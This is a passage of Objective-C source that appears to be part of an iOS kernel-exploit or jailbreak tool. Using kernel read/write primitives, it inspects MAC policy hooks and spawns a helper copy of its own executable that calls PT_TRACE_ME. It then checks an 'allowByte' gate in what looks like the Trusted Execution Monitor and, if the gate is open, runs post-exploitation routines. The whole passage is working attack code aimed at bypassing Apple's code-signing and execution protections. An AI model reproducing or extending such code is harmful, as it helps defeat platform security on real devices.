                  TXMP1_LOG(@"MACPOL %s ops=%#llx runInvRaw=%#llx dbgHookRaw=%#llx dbgStatic=%#llx", pname, (unsigned long long)ops, (unsigned long long)hRun, (unsigned long long)hDbg, (unsigned long long)hDbgStatic);
              }
          }
      }

      // posix_spawn own signed executable as helper
      NSString* exePath = NSBundle.mainBundle.executablePath;
      const char* exeC = [exePath UTF8String];
      int pfd[2] = {-1, -1};
      int pipeRc = pipe(pfd);
      TXMP1_LOG(@"exePath=%@ pipeRc=%d fds=%d,%d", exePath, pipeRc, pfd[0], pfd[1]);
      if (pipeRc == 0) {
          fcntl(pfd[1], F_SETFD, 0); // ensure write fd survives spawn
          char fdStr[32]; snprintf(fdStr, sizeof(fdStr), "%d", pfd[1]);
          char* cargv[4];
          cargv[0] = (char*)exeC;
          cargv[1] = "--p1z4-helper";
          cargv[2] = fdStr;
          cargv[3] = NULL;
          posix_spawnattr_t attr; posix_spawnattr_init(&attr);
          pid_t cpid = -1;
          int sperr = posix_spawn(&cpid, exeC, NULL, &attr, cargv, environ);
          posix_spawnattr_destroy(&attr);
          close(pfd[1]); pfd[1] = -1;
          TXMP1_LOG(@"posix_spawn rc=%d (errno=%d) cpid=%d", sperr, errno, cpid);
          if (sperr == 0 && cpid > 1) {
              fcntl(pfd[0], F_SETFL, O_NONBLOCK);
              int cb[2] = {-777, -777}; int got = 0;
              for (int t = 0; t < 100 && got < (int)sizeof(cb); t++) {
                  ssize_t n = read(pfd[0], ((uint8_t*)cb) + got, sizeof(cb) - got);
                  if (n > 0) got += (int)n;
                  else usleep(20000);
              }
              close(pfd[0]); pfd[0] = -1;
              TXMP1_LOG(@"helper read got=%d childPTTraceMe ret=%d errno=%d", got, cb[0], cb[1]);
              P1z4LogState("after_helper_pt_trace_me", txmAS, procRO, map, selfProc, gateByteAddr);
              usleep(600000);
              P1z4LogState("after_helper_exit_window", txmAS, procRO, map, selfProc, gateByteAddr);
              int stc = 0; pid_t wp = -1;
              for (int w = 0; w < 40; w++) { wp = waitpid(cpid, &stc, WNOHANG); if (wp == cpid) break; usleep(50000); }
              TXMP1_LOG(@"reap child wp=%d status=%#x", wp, stc);
          } else {
              if (pfd[0] >= 0) close(pfd[0]);
          }
      }

      uint8_t abEnd = 0; TXMP1Read(txmAS + 0x30, &abEnd, 1);
      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d allowByte=%u PASS", ds, abEnd);
      if ((abEnd & 1) && ds == KRWStatusOK) {
          P1rPostExecAll(map);
      }
      finish(ds == KRWStatusOK);
    });
}
